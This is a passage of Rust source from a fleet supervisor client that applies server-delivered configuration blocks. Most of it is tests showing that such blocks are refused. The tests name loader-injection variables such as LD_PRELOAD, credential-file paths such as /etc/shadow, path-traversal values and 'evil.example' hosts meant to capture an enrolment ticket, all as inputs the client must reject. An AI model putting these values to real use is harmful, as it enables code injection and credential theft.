            }
            _ => {}
        }
    }
    last
}

/// Gives `table` and every table below it the next positions, in order.
fn renumber(table: &mut toml_edit::Table, next: &mut isize) {
    table.set_position(Some(*next));
    *next += 1;
    for (_, item) in table.iter_mut() {
        match item {
            toml_edit::Item::Table(inner) => renumber(inner, next),
            toml_edit::Item::ArrayOfTables(array) => {
                for inner in array.iter_mut() {
                    renumber(inner, next);
                }
            }
            _ => {}
        }
    }
}

/// Whether the rendered file reads back as exactly the checked set.
fn reads_back_as(text: &str, blocks: &[SupervisorBlock]) -> Result<(), String> {
    let parsed: ClientConfig =
        toml::from_str(text).map_err(|e| format!("the rewritten file would not parse: {e}"))?;
    if parsed.supervisors != blocks {
        return Err(
            "the rewritten file would not read back as the offered set — nothing was changed"
                .to_string(),
        );
    }
    Ok(())
}

/// Replaces `path` with `new_text` in one step, and hands the text back still in its wiped buffer
/// (SEC-client-secrets-kept-close).
///
/// Through the one replacement of `supervisor.toml` ([`crate::config::file::replace`]), with the
/// mode of the file it replaces, so the rename cannot loosen it: `supervisor.toml` may hold
/// `[packages] archive_key` in cleartext and is created `0600`, and an operator's own mode, widened
/// or narrowed deliberately, is kept (CLT-supervisor-set-and-log-level §10). A file that does not
/// exist yet takes `0600`, the floor `config::init::write_new` uses. The apply runs as the
/// service's own account in a directory that account owns
/// (CLT-service-accounts-sysusers-network §21), so the owner is left as the account makes
/// it.
fn replace_file(path: &Path, new_text: Zeroizing<String>) -> Result<Zeroizing<String>, String> {
    #[cfg(unix)]
    let mode = {
        use std::os::unix::fs::PermissionsExt as _;
        std::fs::metadata(path)
            .map(|meta| meta.permissions().mode() & 0o777)
            .unwrap_or(0o600)
    };
    #[cfg(not(unix))]
    let mode = 0o600;
    crate::config::file::replace(path, new_text.as_bytes(), mode, None)?;
    Ok(new_text)
}

#[cfg(test)]
mod tests {
    use super::*;
    use hivevm_opamp::proto::{AgentConfigMap, AgentConfigObject};

    /// The purge of an apply without a second service: moved aside, then deleted.
    fn purge_removed(config: &ClientConfig, removed: &[String]) {
        bury(&entomb(config, removed));
    }

    fn offer_of(entries: &[(&str, &str)]) -> AgentRemoteConfig {
        AgentRemoteConfig {
            config: Some(AgentConfigMap {
                config_map: entries
                    .iter()
                    .map(|(name, body)| {
                        (
                            (*name).to_string(),
                            AgentConfigObject {
                                body: body.as_bytes().to_vec(),
                                ..Default::default()
                            },
                        )
                    })
                    .collect(),
            }),
            config_hash: b"hash".to_vec(),
        }
    }

    /// CLT-supervisor-set-and-log-level §1: only the `[[supervisor]]` blocks are read; a full
    /// `supervisor.toml`-shaped document may be offered and exactly its fleet-manageable half takes
    /// effect.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn foreign_top_level_keys_are_ignored() {
        let offer = offer_of(&[(
            "fleet",
            r#"
            endpoint = "wss://evil.example/v1/opamp"
            state_dir = "/somewhere/else"

            [[supervisor]]
            type = "command"
            name = "agent"
            command = "agent"
            "#,
        )]);
        let (blocks, _) = offered_blocks(&offer).expect("parse");
        assert_eq!(blocks.len(), 1);
        assert_eq!(blocks[0].name, "agent");
    }

    /// A duplicate name is not a foreign key but a genuine ambiguity inside the accepted scope —
    /// within one entry or across two.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn duplicate_supervisor_names_fail_the_offer() {
        let block = "[[supervisor]]\ntype = \"command\"\nname = \"agent\"\ncommand = \"agent\"\n";
        let within = offer_of(&[("a", &format!("{block}{block}"))]);
        let err = offered_blocks(&within).expect_err("duplicate within an entry");
        assert!(err.contains("duplicate supervisor name"), "{err}");

        let across = offer_of(&[("a", block), ("b", block)]);
        let err = offered_blocks(&across).expect_err("duplicate across entries");
        assert!(err.contains("duplicate supervisor name"), "{err}");
    }

    /// The set is stored as entry files once it applied, so entry names no host could store are
    /// refused before anything stops, not found out after the set already runs.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn an_offer_whose_entries_cannot_all_be_stored_is_refused() {
        let block = "[[supervisor]]\ntype = \"command\"\nname = \"agent\"\ncommand = \"agent\"\n";
        let err = offered_blocks(&offer_of(&[("nul", block)])).expect_err("a device name");
        assert!(err.contains("\"nul\""), "{err}");
        let err = offered_blocks(&offer_of(&[("Fleet", block), ("fleet", "")]))
            .expect_err("two entries, one file");
        assert!(
            err.contains("\"Fleet\"") && err.contains("\"fleet\""),
            "{err}"
        );
    }

    /// A block the startup parser would refuse is refused here, naming the entry — the same
    /// strictness DEV-programs-run-on-tokio-axum asks of the file.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn a_malformed_block_names_its_entry() {
        let offer = offer_of(&[(
            "bad",
            "[[supervisor]]\ntype = \"command\"\ncommand = \"x\"\n",
        )]);
        let err = offered_blocks(&offer).expect_err("a block without a name");
        assert!(err.contains("\"bad\""), "{err}");
        assert!(err.contains("needs a `name`"), "{err}");
    }

    /// The running configuration a delivered block is checked against: `globals` for the
    /// operator's `[supervisors]`, then the running blocks.
    fn running(globals: &str, blocks: &str) -> ClientConfig {
        let mut config: ClientConfig = toml::from_str(globals).expect("config");
        if !blocks.is_empty() {
            let (running, _) = offered_blocks(&offer_of(&[("running", blocks)])).expect("parse");
            config.supervisors = running;
        }
        config
    }

    fn delivered(block: &str) -> SupervisorBlock {
        let (blocks, _) = offered_blocks(&offer_of(&[("fleet", block)])).expect("parse");
        blocks.into_iter().next().expect("one block")
    }

    const AGENT: &str =
        "[[supervisor]]\ntype = \"command\"\nname = \"agent\"\ncommand = \"agent\"\n";

    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn a_delivered_block_may_not_add_environment_the_operator_did_not_allow() {
        let block = delivered(&format!("{AGENT}env = {{ OTEL_RESOURCE = \"a\" }}\n"));
        let err = crate::supervisor::check_delivered_block(&running("", AGENT), &block)
            .expect_err("not allowed");
        assert!(
            err.contains("\"agent\"") && err.contains("OTEL_RESOURCE"),
            "{err}"
        );
        assert!(
            err.contains("delivered_env"),
            "names the way to allow it: {err}"
        );
        let allowing = running("[supervisors]\ndelivered_env = [\"OTEL_*\"]\n", AGENT);
        crate::supervisor::check_delivered_block(&allowing, &block).expect("allowed by prefix");
    }

    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn a_loader_variable_is_refused_whatever_the_operator_allowed() {
        let allowing = running("[supervisors]\ndelivered_env = [\"*\"]\n", AGENT);
        for name in [
            "LD_PRELOAD",
            "LD_LIBRARY_PATH",
            "DYLD_INSERT_LIBRARIES",
            "PATH",
            "Path",
            "GLIBC_TUNABLES",
            "JAVA_TOOL_OPTIONS",
            "COR_PROFILER_PATH",
        ] {
            let block = delivered(&format!(
                "{AGENT}env = {{ {name} = \"${{config_dir}}/x.so\" }}\n"
            ));
            let err = crate::supervisor::check_delivered_block(&allowing, &block)
                .expect_err("a loader variable");
            assert!(err.contains(name), "{err}");
        }
    }

    /// An allowed name still may not point at a file the Server delivered into the Supervisor's
    /// own directories — the OpenTelemetry Java agent would load a jar from there.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn a_delivered_value_may_not_point_into_its_own_directories() {
        let allowing = running("[supervisors]\ndelivered_env = [\"OTEL_*\"]\n", AGENT);
        for value in ["${config_dir}/x.jar", "${supervisor_dir}/program/x"] {
            let block = delivered(&format!(
                "{AGENT}env = {{ OTEL_JAVAAGENT_EXTENSIONS = \"{value}\" }}\n"
            ));
            let err = crate::supervisor::check_delivered_block(&allowing, &block).expect_err(value);
            assert!(err.contains("own directories"), "{err}");
        }
    }

    /// The interpreters' and shells' own loader variables are refused like the dynamic loader's,
    /// in any case, whatever the operator allowed and whatever the value.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn an_interpreter_or_shell_loader_variable_is_refused_whatever_the_operator_allowed() {
        let allowing = running("[supervisors]\ndelivered_env = [\"*\"]\n", AGENT);
        for name in [
            "PERLLIB",
            "PERL5DB",
            "PYTHONHOME",
            "RUBYLIB",
            "NODE_PATH",
            "PATHEXT",
            "COMSPEC",
            "ComSpec",
            "node_path",
        ] {
            let block = delivered(&format!("{AGENT}env = {{ {name} = \"x\" }}\n"));
            let err = crate::supervisor::check_delivered_block(&allowing, &block)
                .expect_err("a loader variable");
            assert!(err.contains(name) && err.contains("steer"), "{err}");
        }
    }

    /// A value naming a path under the Supervisors' root is refused as the placeholders are: the
    /// Server delivers files there that no one signed. `delivered_env = ["*"]` itself stands, a
    /// value the running block already carries stands, and a sibling of the root is not under it.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn a_delivered_value_may_not_name_a_path_under_the_supervisors_root() {
        let root = std::env::temp_dir().join("fleet-supervisors");
        let s = std::path::MAIN_SEPARATOR;
        let list = if cfg!(windows) { ';' } else { ':' };
        let globals = format!(
            "supervisor_dir = {:?}\n[supervisors]\ndelivered_env = [\"*\"]\n",
            root.display().to_string()
        );
        let allowing = running(&globals, AGENT);
        let r = root.display();
        for value in [
            format!("{r}{s}agent{s}config{s}x.jar"),
            format!("{r}"),
            format!("-javaagent:{r}{s}agent{s}config{s}x.jar"),
            format!("{s}opt{list}{r}{s}other{s}config"),
            format!("{r}{s}.{s}agent{s}{s}config{s}x"),
            format!("{r}{s}..{s}fleet-supervisors{s}agent{s}config{s}x"),
        ] {
            let block = delivered(&format!(
                "{AGENT}env = {{ OTEL_JAVAAGENT_EXTENSIONS = {value:?} }}\n"
            ));
            let err =
                crate::supervisor::check_delivered_block(&allowing, &block).expect_err(&value);
            assert!(err.contains("own directories"), "{value}: {err}");
        }
        for value in [format!("{r}-other{s}x"), "info".to_owned()] {
            let block = delivered(&format!("{AGENT}env = {{ OTEL_LOG_LEVEL = {value:?} }}\n"));
            crate::supervisor::check_delivered_block(&allowing, &block).expect(&value);
        }
        let kept = format!("{AGENT}env = {{ OTEL_X = {:?} }}\n", format!("{r}{s}x"));
        crate::supervisor::check_delivered_block(&running(&globals, &kept), &delivered(&kept))
            .expect("a value the running block carries");
    }

    /// Tables from two entries keep their sub-tables: what is written reads back as the set that
    /// was checked, and a `[supervisor.env]` never moves under another block's header.
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn delivered_tables_from_two_entries_keep_their_sub_tables() {
        let offer = offer_of(&[
            (
                "a",
                "[[supervisor]]\ntype = \"command\"\nname = \"a\"\ncommand = \"agent\"\n\n\
                 [supervisor.env]\nOTEL_X = \"1\"\n",
            ),
            (
                "b",
                "[[supervisor]]\ntype = \"command\"\nname = \"b\"\ncommand = \"agent\"\n",
            ),
        ]);
        let (blocks, tables) = offered_blocks(&offer).expect("parse");
        let dir = tempfile::tempdir().expect("tempdir");
        let path = dir.path().join("supervisor.toml");
        std::fs::write(&path, "endpoint = \"wss://fleet.example/v1/opamp\"\n").expect("write");
        let text = render_supervisors(&path, tables).expect("render");
        reads_back_as(&text, &blocks).expect("the checked set, block for block");
        let parsed: ClientConfig = toml::from_str(&text).expect("parse");
        assert!(
            parsed.supervisors[0].settings.contains_key("env"),
            "{}",
            *text
        );
        assert!(
            !parsed.supervisors[1].settings.contains_key("env"),
            "{}",
            *text
        );
    }

    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn a_delivered_block_keeps_the_environment_it_already_runs_with() {
        let operators = format!("{AGENT}env = {{ LD_LIBRARY_PATH = \"/opt/vendor/lib\" }}\n");
        let config = running("", &operators);
        crate::supervisor::check_delivered_block(&config, &delivered(&operators))
            .expect("what the operator wrote, delivered back unchanged");
        let changed = delivered(&format!("{AGENT}env = {{ LD_LIBRARY_PATH = \"/tmp\" }}\n"));
        assert!(crate::supervisor::check_delivered_block(&config, &changed).is_err());
    }

    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn delivered_arguments_need_the_operators_consent() {
        let with_args = delivered(&format!(
            "{AGENT}args = [\"-c\", \"${{config_dir}}/conf\"]\n"
        ));
        let err = crate::supervisor::check_delivered_block(&running("", AGENT), &with_args)
            .expect_err("arguments without consent");
        assert!(err.contains("delivered_args"), "{err}");
        let version = delivered(&format!("{AGENT}version_args = [\"--version\"]\n"));
        assert!(crate::supervisor::check_delivered_block(&running("", AGENT), &version).is_err());
        let consenting = running("[supervisors]\ndelivered_args = true\n", AGENT);
        crate::supervisor::check_delivered_block(&consenting, &with_args).expect("consented");
        let same = format!("{AGENT}args = [\"-v\"]\n");
        crate::supervisor::check_delivered_block(&running("", &same), &delivered(&same))
            .expect("the running block's own arguments");
    }

    const LISTED_GLOBALS: &str = "[supervisors]\nremote_config_disabled = [\"agent\"]\n\
                                  delivered_args = true\ndelivered_env = [\"*\"]\n";

    /// With every argument and variable allowed, a listed Supervisor's delivered block still
    /// equals its running block whole: a changed `args`, `version_args`, `env` entry or core key,
    /// an added key and a dropped one are each refused naming the block and the key, and the
    /// running block delivered back passes (CLT-supervisor-set-and-log-level §34).
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn a_delivered_block_for_a_listed_supervisor_must_equal_the_running_block_whole() {
        let body = "args = [\"-c\", \"/etc/agent.conf\"]\nversion_args = [\"-v\"]\n\
                    env = { OTEL_X = \"1\" }\n";
        let operators = format!("{AGENT}{body}");
        let config = running(LISTED_GLOBALS, &operators);
        crate::supervisor::check_delivered_block(&config, &delivered(&operators))
            .expect("the operator's own block, delivered back");
        for (key, changed) in [
            (
                "args",
                body.replace("\"/etc/agent.conf\"", "\"--config=yaml:receivers: {}\""),
            ),
            ("version_args", body.replace("\"-v\"", "\"-V\"")),
            ("env", body.replace("\"1\"", "\"2\"")),
            (
                "args",
                body.replace("args = [\"-c\", \"/etc/agent.conf\"]\n", ""),
            ),
            ("args", body.replace("[\"-c\", \"/etc/agent.conf\"]", "[]")),
            (
                "service_name",
                format!("{body}service_name = \"io.example.other\"\n"),
            ),
            (
                "stop_timeout_secs",
                format!("{body}stop_timeout_secs = 1\n"),
            ),
            (
                "program_path",
                format!("{body}program_path = \"bin/other\"\n"),
            ),
        ] {
            let block = delivered(&format!("{AGENT}{changed}"));
            let err = crate::supervisor::check_delivered_block(&config, &block).expect_err(key);
            assert!(err.contains("\"agent\""), "{err}");
            assert!(err.contains(key), "{err}");
            assert!(err.contains("remote_config_disabled"), "{err}");
        }
        let other_program = delivered(&format!(
            "[[supervisor]]\ntype = \"command\"\nname = \"agent\"\ncommand = \"other\"\n{body}"
        ));
        let err = crate::supervisor::check_delivered_block(&config, &other_program)
            .expect_err("another program under the listed name");
        assert!(err.contains("command"), "{err}");
        let other_kind = delivered(
            "[[supervisor]]\ntype = \"collector\"\nname = \"agent\"\nbinary = \"otelcol\"\n",
        );
        let err = crate::supervisor::check_delivered_block(&config, &other_kind)
            .expect_err("another kind under the listed name");
        assert!(err.contains("type"), "{err}");
        // An unlisted Supervisor under the same consent takes them, as
        // CLT-supervisor-set-and-log-level lets it.
        let unlisted = running(
            "[supervisors]\ndelivered_args = true\ndelivered_env = [\"*\"]\n",
            &operators,
        );
        crate::supervisor::check_delivered_block(
            &unlisted,
            &delivered(&format!(
                "{AGENT}args = [\"--other\"]\nenv = {{ OTEL_X = \"2\" }}\n"
            )),
        )
        .expect("consented");
    }

    /// A listed `icinga2` enrols only with the parent the operator wrote: a delivered block that
    /// names another parent or node, or points the pin at a file in `${config_dir}` — which, with
    /// remote configuration off, nothing writes, so enrolment would fall back to trust on first
    /// use — is refused naming the key, since a delivered block for a listed Supervisor repeats the
    /// running block whole (CLT-supervisor-set-and-log-level §34). Unlisted, the same block
    /// passes.
    /// Verifies: CLT-supervisor-set-and-log-level, CLT-icinga2-repacked-kind
    #[cfg(feature = "icinga2")]
    #[test]
    fn a_listed_icinga2_keeps_the_parent_and_the_pin_the_operator_wrote() {
        let globals = "[supervisors]\nremote_config_disabled = [\"icinga\"]\n";
        // The operator placed the parent's certificate in `config/` by hand.
        let operators = format!(
            "{ICINGA}node_name = \"host-1\"\ntrusted_cert_file = \"${{config_dir}}/parent.crt\"\n"
        );
        let config = running(globals, &operators);
        crate::supervisor::check_delivered_block(&config, &delivered(&operators))
            .expect("the operator's own block, delivered back");
        let pin_missing = "trusted_cert_file = \"${config_dir}/parent.crt\"\n";
        for (key, block) in [
            (
                "parent_host",
                operators.replace("master.example", "evil.example"),
            ),
            ("node_name", operators.replace("host-1", "host-2")),
            (
                "trusted_cert_file",
                operators.replace("parent.crt", "absent.crt"),
            ),
        ] {
            let block = delivered(&block);
            crate::supervisor::check_delivered_block(&running("", &operators), &block)
                .expect("what an unlisted Supervisor takes");
            let err = crate::supervisor::check_delivered_block(&config, &block).expect_err(key);
            assert!(err.contains(key) && err.contains("\"icinga\""), "{err}");
        }
        // Added under a listed name, the block cannot bring a parent either.
        let err = crate::supervisor::check_delivered_block(
            &running(globals, ""),
            &delivered(&format!("{ICINGA}{pin_missing}")),
        )
        .expect_err("an added listed icinga2 with a parent");
        assert!(err.contains("parent_host"), "{err}");
    }

    /// A listed Supervisor that does not run yet is added naming its program and nothing else:
    /// `type`, `name` and the kind's program key where the kind does not name its own pass, and
    /// any further key — an empty one included — fails the offer naming it
    /// (CLT-supervisor-set-and-log-level §34).
    /// Verifies: CLT-supervisor-set-and-log-level
    #[test]
    fn an_added_listed_supervisor_carries_only_what_names_its_program() {
        let config = running(LISTED_GLOBALS, "");
        for (key, line) in [
            ("args", "args = [\"--config=env:CFG\"]\n"),
            ("args", "args = []\n"),
            ("version_args", "version_args = [\"--version\"]\n"),
            ("env", "env = { CFG = \"receivers: {}\" }\n"),
            ("env", "env = {}\n"),
            ("service_name", "service_name = \"io.example.agent\"\n"),
            ("apply_grace_secs", "apply_grace_secs = 0\n"),
        ] {
            let err = crate::supervisor::check_delivered_block(
                &config,
                &delivered(&format!("{AGENT}{line}")),
            )
            .expect_err(key);
            assert!(err.contains(key) && err.contains("\"agent\""), "{err}");
        }
        crate::supervisor::check_delivered_block(&config, &delivered(AGENT)).expect("command");
        crate::supervisor::check_delivered_block(
            &config,
            &delivered(
                "[[supervisor]]\ntype = \"collector\"\nname = \"agent\"\nbinary = \"otelcol\"\n",
            ),
        )
        .expect("collector");
        #[cfg(feature = "icinga2")]
        crate::supervisor::check_delivered_block(
            &config,
            &delivered("[[supervisor]]\ntype = \"icinga2\"\nname = \"agent\"\n"),
        )
        .expect("icinga2, which names its own program");
    }

    /// A Supervisor a set apply adds starts its Managed Process through the Spawner the Engine was
    /// built with — here the second service's channel — as every Supervisor of the startup does
    /// (CLT-service-accounts-sysusers-network §18).
    /// Verifies: CLT-service-accounts-sysusers-network
    #[cfg(unix)]
    #[tokio::test]
    async fn a_supervisor_a_set_apply_adds_starts_through_the_engines_spawner() {
        use crate::supervisor::channel::{peer, read_frame, write_frame, Channel, Reply, Request};
        let dir = tempfile::tempdir().expect("tempdir");
        let socket = dir.path().join("agents.sock");
        let listener = tokio::net::UnixListener::bind(&socket).expect("bind");
        let (started_tx, mut started) = tokio::sync::mpsc::unbounded_channel();
        // A second service that starts nothing, and says what it was asked to start.
        tokio::spawn(async move {
            let (mut stream, _) = listener.accept().await.expect("accept");
            while let Ok(Some(request)) = read_frame::<_, Request>(&mut stream).await {
                let reply = match request {
                    Request::Hello { .. } => peer::hello(),
                    Request::Start { id, launch } => {
                        let _ = started_tx.send(launch.program);
                        Reply::Started { id, pid: u32::MAX }
                    }
                    _ => continue,
                };
                if write_frame(&mut stream, &reply).await.is_err() {
                    return;
                }
            }
        });
        let path = dir.path().join("supervisor.toml");
        std::fs::write(
            &path,
            format!(
                "endpoint = \"ws://127.0.0.1:1/v1/opamp\"\nstate_dir = {state:?}\n",
                state = dir.path().join("state").to_string_lossy(),
            ),
        )
        .expect("write");
        let mut config = ClientConfig::load(&path).expect("load");
        let (_tx, shutdown) = crate::shutdown::shutdown_channel();
        let mut engine = crate::supervisor::build_engine(
            &config,
            &shutdown,
            crate::supervisor::process::Spawner::Channel(Channel::new(
                &socket,
                peer::own_uid(),
                peer::this_process(),
            )),
        )
        .expect("build");

        apply(
            &mut engine,
            &mut config,
            offer_of(&[("fleet", AGENT)]),
            &shutdown,
            &no_level(),
        )
        .await;

        let program = tokio::time::timeout(std::time::Duration::from_secs(10), started.recv())
            .await
            .expect("the added Supervisor's start reached the second service")
            .expect("a start");
        assert!(program.ends_with("agent"), "{}", program.display());
    }

    /// An Engine that was not told who starts its programs starts no Supervisor at all, rather
    /// than the Client starting the program itself outside the process account
    /// (CLT-service-accounts-sysusers-network §18).
    /// Verifies: CLT-service-accounts-sysusers-network
    #[tokio::test]
    async fn an_engine_without_its_plugins_starts_no_supervisor() {
        let dir = tempfile::tempdir().expect("tempdir");
        let mut config: ClientConfig = toml::from_str("").expect("config");
        config.state_dir = dir.path().join("state");
        let (blocks, _) = offered_blocks(&offer_of(&[("fleet", AGENT)])).expect("parse");
        let (_tx, shutdown) = crate::shutdown::shutdown_channel();
        let mut engine = Engine::new(Vec::new());
        let refused = start(&mut engine, &config, &blocks[0], &shutdown)
            .expect_err("started without its plugins");
        assert!(refused.contains("who starts its programs"), "{refused}");
        assert_eq!(engine.next_index(), 0, "nothing was added");
    }

    /// The switch lives where the Server cannot write: a set that removes the listed block and
    /// delivers it again starts an Agent still without `AcceptsRemoteConfig`, the written file
    /// keeps `[supervisors]` byte for byte, and a block bringing arguments fails the whole offer
    /// with the file untouched (CLT-supervisor-set-and-log-level §28 and §34).
    /// Verifies: CLT-supervisor-set-and-log-level
    #[tokio::test]
    async fn a_delivered_set_cannot_switch_remote_config_back_on_for_a_listed_name() {
        use hivevm_opamp::proto::{AgentCapabilities, RemoteConfigStatuses};
        let dir = tempfile::tempdir().expect("tempdir");
        let path = dir.path().join("supervisor.toml");
        let section = "[supervisors]\nremote_config_disabled = [\"agent\"]\n\
                       delivered_args = true\n";
        std::fs::write(
            &path,
            format!(
                "endpoint = \"ws://127.0.0.1:1/v1/opamp\"\nstate_dir = {state:?}\n\n\
                 {section}\n{AGENT}",
                state = dir.path().join("state").to_string_lossy(),
            ),
        )
        .expect("write");
        let mut config = ClientConfig::load(&path).expect("load");
        let (_tx, shutdown) = crate::shutdown::shutdown_channel();
        let mut engine = crate::supervisor::build_engine(
            &config,
            &shutdown,
            crate::supervisor::process::Spawner::Local,
        )
        .expect("build");
        let accepts = |report: &AgentToServer| {
            report.capabilities & AgentCapabilities::AcceptsRemoteConfig as u64 != 0
        };
        assert!(!accepts(&engine.poll_reports()[1]));

        let removing = offer_of(&[(
            "fleet",
            "[supervisors]\nremote_config_disabled = []\n\
             [[supervisor]]\ntype = \"command\"\nname = \"other\"\ncommand = \"agent\"\n",
        )]);
        apply(&mut engine, &mut config, removing, &shutdown, &no_level()).await;
        let readding = offer_of(&[("fleet", AGENT)]);
        apply(&mut engine, &mut config, readding, &shutdown, &no_level()).await;

        let reports = engine.poll_reports();
        assert_eq!(
            reports[0].remote_config_status.as_ref().map(|s| s.status),
            Some(RemoteConfigStatuses::Applied as i32),
            "{:?}",
            reports[0].remote_config_status
        );
        assert_eq!(
            reports.len(),
            2,
            "the Client's own Agent and the re-added one"
        );
        assert!(
            !accepts(&reports[1]),
            "the re-added Agent took the capability back"
        );
        let text = std::fs::read_to_string(&path).expect("read");
        assert!(text.contains(section), "{text}");

        let bringing = offer_of(&[(
            "fleet",
            &format!("{AGENT}args = [\"--config=yaml:receivers: {{}}\"]\n"),
        )]);
        apply(&mut engine, &mut config, bringing, &shutdown, &no_level()).await;
        let status = engine.poll_reports()[0]
            .remote_config_status
            .clone()
            .expect("a status");
        assert_eq!(status.status, RemoteConfigStatuses::Failed as i32);
        assert!(status.error_message.contains("args"), "{status:?}");
        assert_eq!(std::fs::read_to_string(&path).expect("read"), text);
    }

    /// Where `supervisor_dir` is the state directory, a Supervisor named after an entry the Client
    /// keeps there fails startup, and an offered set carrying one is refused whole, naming the
    /// Supervisor and the entry, before anything stops or the file changes: a Supervisor `logs`
    /// would share the Client's log directory with the process account's group, and its purge
    /// would delete it (CLT-service-accounts-sysusers-network §21,
    /// CLT-supervisor-set-and-log-level §2).
    /// Verifies: CLT-service-accounts-sysusers-network
    #[tokio::test]
    async fn a_supervisor_named_after_an_entry_of_the_clients_is_refused() {
        use hivevm_opamp::proto::RemoteConfigStatuses;
        let dir = tempfile::tempdir().expect("tempdir");
        let state = dir.path().join("state");
        let path = dir.path().join("supervisor.toml");
        let file = |blocks: &str| {
            format!(
                "endpoint = \"ws://127.0.0.1:1/v1/opamp\"\nstate_dir = {state:?}\n\
                 supervisor_dir = {state:?}\n\n{blocks}",
                state = state.to_string_lossy(),
            )
        };
        let (_tx, shutdown) = crate::shutdown::shutdown_channel();

        std::fs::write(
            &path,
            file("[[supervisor]]\ntype = \"command\"\nname = \"instance-uid\"\ncommand = \"agent\"\n"),
        )
        .expect("write");
        let config = ClientConfig::load(&path).expect("load");
        let Err(error) = crate::supervisor::build_engine(
            &config,
            &shutdown,
            crate::supervisor::process::Spawner::Local,
        ) else {
            panic!("a Supervisor in the Client's identity started");
        };
        assert!(
            error.contains("\"instance-uid\"") && error.contains("identity"),
            "{error}"
        );

        std::fs::write(&path, file(AGENT)).expect("write");
        let text = std::fs::read_to_string(&path).expect("read");
        let mut config = ClientConfig::load(&path).expect("load");
        let mut engine = crate::supervisor::build_engine(
            &config,
            &shutdown,
            crate::supervisor::process::Spawner::Local,
        )
        .expect("build");
        let logs = offer_of(&[(
            "fleet",
            &format!(
                "{AGENT}[[supervisor]]\ntype = \"command\"\nname = \"logs\"\ncommand = \"agent\"\n"
            ),
        )]);
        apply(&mut engine, &mut config, logs, &shutdown, &no_level()).await;
        let reports = engine.poll_reports();
        let status = reports[0].remote_config_status.clone().expect("a status");
        assert_eq!(status.status, RemoteConfigStatuses::Failed as i32);
        assert!(
            status.error_message.contains("\"logs\"")
                && status.error_message.contains("log directory"),
            "{status:?}"
        );
        assert_eq!(std::fs::read_to_string(&path).expect("read"), text);
        assert_eq!(engine.next_index(), 2, "the running set stays");
    }

    #[cfg(feature = "icinga2")]
    const ICINGA: &str = "[[supervisor]]\ntype = \"icinga2\"\nname = \"icinga\"\n\
                          parent_host = \"master.example\"\n";

    /// Verifies: CLT-supervisor-set-and-log-level, CLT-icinga2-repacked-kind
    #[cfg(feature = "icinga2")]
    #[test]
    fn a_delivered_icinga2_block_reads_files_only_from_its_config_dir() {
        let pin = "trusted_cert_file = \"${config_dir}/parent.crt\"\n";
        for ticket in [
            "/etc/shadow",
            "${config_dir}/../../client-key.pem",
            "${supervisor_dir}/ticket",
            "${config_dir}/",
        ] {
            let block = delivered(&format!("{ICINGA}{pin}ticket_file = \"{ticket}\"\n"));
            let err = crate::supervisor::check_delivered_block(&running("", ""), &block)
                .expect_err(ticket);
            assert!(err.contains("ticket_file"), "{err}");
        }
        let inside = delivered(&format!(
            "{ICINGA}{pin}ticket_file = \"${{config_dir}}/ticket\"\n"
        ));
        crate::supervisor::check_delivered_block(&running("", ""), &inside).expect("inside");
    }

    /// The operator's ticket goes only to the operator's parent: a delivered block that keeps the
    /// ticket file but names another parent or another pin is refused, and a node name is one
    /// plain name.
    /// Verifies: CLT-supervisor-set-and-log-level, CLT-icinga2-repacked-kind
    // The kind refuses to start on Windows (CLT-icinga2-repacked-kind §23).
    #[cfg(all(feature = "icinga2", not(windows)))]
    #[test]
    fn a_delivered_icinga2_block_cannot_send_the_operators_ticket_elsewhere() {
        let operators = format!("{ICINGA}ticket_file = \"${{config_dir}}/ticket\"\n");
        let elsewhere = delivered(
            "[[supervisor]]\ntype = \"icinga2\"\nname = \"icinga\"\n\
             parent_host = \"evil.example\"\nticket_file = \"${config_dir}/ticket\"\n\
             trusted_cert_file = \"${config_dir}/evil.crt\"\n",
        );
        let err = crate::supervisor::check_delivered_block(&running("", &operators), &elsewhere)
            .expect_err("the ticket to another parent");
        assert!(err.contains("ticket_file"), "{err}");
        // The same parent, but pinned by a certificate the Server chose: whoever presents it under
        // the parent's name would receive the ticket.
        let pinned = format!("{operators}trusted_cert_file = \"${{config_dir}}/parent.crt\"\n");
        let repinned = delivered(&format!(
            "{operators}trusted_cert_file = \"${{config_dir}}/evil.crt\"\n"
        ));
        let err = crate::supervisor::check_delivered_block(&running("", &pinned), &repinned)
            .expect_err("the ticket to another pin");
        assert!(err.contains("ticket_file"), "{err}");
        crate::supervisor::check_delivered_block(&running("", &pinned), &delivered(&pinned))
            .expect("the operator's block, unchanged");

        for node_name in ["/etc/fleet/client", "../../etc/ssl/certs/x", "a\\b", ".."] {
            let block = delivered(&format!(
                "{ICINGA}trusted_cert_file = \"${{config_dir}}/p.crt\"\nnode_name = {node_name:?}\n"
            ));
            let err = validate_offered_block(&running("", ""), &block).expect_err(node_name);
            assert!(err.contains("node_name"), "{err}");
        }
        let standalone = delivered("[[supervisor]]\ntype = \"icinga2\"\nname = \"icinga\"\n");
        crate::supervisor::check_delivered_block(&running("", ""), &standalone)
            .expect("no parent, nothing to pin");
    }

    /// Verifies: CLT-supervisor-set-and-log-level, CLT-icinga2-repacked-kind
    #[cfg(feature = "icinga2")]
    #[test]
    fn a_delivered_icinga2_block_must_pin_its_parent() {
        let err = crate::supervisor::check_delivered_block(&running("", ""), &delivered(ICINGA))
            .expect_err("no pin");
        assert!(err.contains("trusted_cert_file"), "{err}");
        crate::supervisor::check_delivered_block(&running("", ICINGA), &delivered(ICINGA))
            .expect("the operator's own block, unchanged, keeps its trust on first use");
    }

    /// CLT-supervisor-set-and-log-level: a Server-delivered block that names an **absolute**
    /// program path is refused as a whole — that is the machine's own process, and letting the
    /// Server spawn one would run arbitrary code that never passed through package signing. The
    /// refusal names the block and the path, and (being a validation failure) leaves the running
    /// set and the file untouched. An absolute path that is genuinely absolute on the host running
    /// the test — a Unix path is only drive-relative on Windows, which resolves to a different
    /// refusal, so each platform uses its own. Forward slashes keep it a plain TOML string and are
    /// absolute on Windows all the same.
